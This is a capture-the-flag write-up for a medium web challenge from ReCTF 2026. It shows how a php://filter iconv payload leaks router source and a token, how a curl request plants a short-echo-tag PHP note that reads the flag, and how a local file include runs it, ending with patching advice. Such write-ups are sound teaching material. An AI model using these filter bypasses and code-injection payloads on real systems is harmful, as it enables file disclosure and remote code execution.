# Open Book: Veil Writeup | ReCTF 2026

Category: Web
Difficulty: Medium

the third open book variant, handbook v2.2 with a "field-notes console" bolted on. this one took me the longest of the three because the flag isnt a php file you can just read, you have to go through the notes console to get to it.

## First look

the runbook lays out the layout like always,

```
Handbook: /var/www/html
Field notes: /var/www/notes — written by the console
Platform secret: /var/www/private/flag — bare value
```

and the router appends `.php` to whatever page name it gets. notice the secret is `/var/www/private/flag`, a **bare value**, no `.php`. so unlike the other open books, i cant just php://filter it, because the router would turn `/var/www/private/flag` into `/var/www/private/flag.php`, which doesnt exist.

the home page also mentions that notes are included by name through the same router, using a "rotating ops token". so there's a token somewhere and a console that writes notes.

![veil home](screenshots/01-home.png)

i'll be honest, i spent a good while stuck here. i tried the usual `../` traversal, url-encoded `..%2f`, double encoding, all of it, trying to just hit the flag directly. ran out of ideas for a bit. the thing that unstuck me was actually re-reading the changelog and home text properly, the "notes console" and "rotating ops token" lines are the whole challenge, not flavor text. the flag is read by a note you write, not by you directly.

## Leaking the router source

to write a note i need the ops token, and to get the token i need the router source. same iconv trick as the redacted variant, because this blocklist (`..`, `/etc`, `/proc`, `/dev`, `base64`, `string.`, `dechunk`, `data:`, `expect://`, `phar://`) kills base64 but leaves `convert.iconv` alone,

```
http://localhost:8082/?page=php://filter/convert.iconv.UTF-8.UTF-16/resource=/var/www/html/index
```

decode the utf-16 and we get `index.php`. the important bits,

```php
const OPS_TOKEN = '7c1e9d84b2a5f36e0c8d4b17a9e2f5c3';
```

and when `action=save`, it checks that token, strips `<?php`, `<?PHP`, `?>` and `<script` out of the body, then writes it to `/var/www/notes/<random>.php`. after include, the output still goes through the same `preg_replace('/rectf26\{[^}]*\}/', 'rectf26{redacted}', $body)` redaction.

so now i have the token, a way to write a php file, and i know the flag gets redacted unless i encode it.

## Writing a note

the strip list is the interesting part, it blocks `<?php` and `?>` but it completely misses the short echo tag `<?=`. that's my way to run php. so the plan is write a note that reads the flag and echoes it.

now about the encoding. my first instinct was base64, so i tried `<?= base64_encode(file_get_contents('/var/www/private/flag'))`. it did not fire. tried `<?= urlencode(base64_encode(...))` too, also nothing. i went down a whole rabbit hole thinking it was a length cap or a function filter, but the actual reason is simpler, base64 output has `+`, `/` and `=` in it, and those get mangled somewhere in the save/url pipeline. bin2hex on the other hand is pure `[0-9a-f]`, nothing any layer wants to reinterpret, and it also sails past the `rectf26{...}` redaction since the output is just hex. so,

```php
<?= bin2hex(file_get_contents('/var/www/private/flag'));
```

saved it,

```
$ curl -s -X POST "http://localhost:8082/?action=save" --data-urlencode "token=7c1e9d84b2a5f36e0c8d4b17a9e2f5c3" --data-urlencode "body=<?= bin2hex(file_get_contents('/var/www/private/flag'));"
{"note":"18978dc4dc58d738"}
```

## Including the note

the router appends `.php`, and the note was saved as `/var/www/notes/18978dc4dc58d738.php`, so i pass the path without the suffix,

```
http://localhost:8082/?page=/var/www/notes/18978dc4dc58d738
```

and it returns hex,

```
726563746632367b73683072745f746167735f346e645f6234736536345f3472335f346c6c5f7930755f6e3333647d0a
```

![hex flag output](screenshots/02-hex-flag.png)

decode it,

```
$ echo 726563746632367b73683072745f746167735f346e645f6234736536345f3472335f346c6c5f7930755f6e3333647d0a | xxd -r -p
rectf26{sh0rt_tags_4nd_b4se64_4r3_4ll_y0u_n33d}
```

short tags and base64/hex really were all i needed, the flag name is basically roasting me for the time i spent on the base64 detour.

```
rectf26{sh0rt_tags_4nd_b4se64_4r3_4ll_y0u_n33d}
```

## Patching

the strip-based filter is the core bug, blacklisting `<?php` and `?>` but forgetting `<?=` is exactly the kind of gap a blocklist always leaves. don't try to sanitize php out of user content, don't write user-controlled content to a `.php` file and include it at all. store notes as plain data and render them as text, never as code. and the same whitelist-not-blacklist point from the other variants applies to the router, `convert.iconv` getting through is the reason the token leaked in the first place.
